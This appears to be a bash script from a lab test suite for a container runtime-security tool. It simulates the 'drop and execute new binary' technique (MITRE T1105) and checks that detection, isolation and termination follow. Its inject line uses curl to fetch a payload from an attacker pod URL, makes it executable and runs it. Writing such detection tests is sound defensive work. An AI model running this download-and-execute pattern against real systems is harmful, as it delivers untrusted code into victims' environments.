#!/usr/bin/env bash
# Scenario 4: download a binary to /tmp and execute it (MITRE T1105). LAB ONLY.
# The payload is a static busybox served by the attacker pod. Executing a newly created binary in
# the container's upper layer trips "Drop and execute new binary in container".
set -euo pipefail
cd "$(dirname "$0")" && . ./lib.sh

PAYLOAD_URL="http://attacker.${ATTACKER_NS}.svc:8000/payload"

attack() {
  log "downloading and executing ${PAYLOAD_URL}"
  inject "curl -s -o /tmp/payload ${PAYLOAD_URL} && chmod +x /tmp/payload && /tmp/payload --help"
}

run_scenario 4 "Drop and execute new binary" "Drop and execute new binary in container" attack \
  KestrelFlagged KestrelIsolated KestrelEvidenceCollected KestrelTerminated
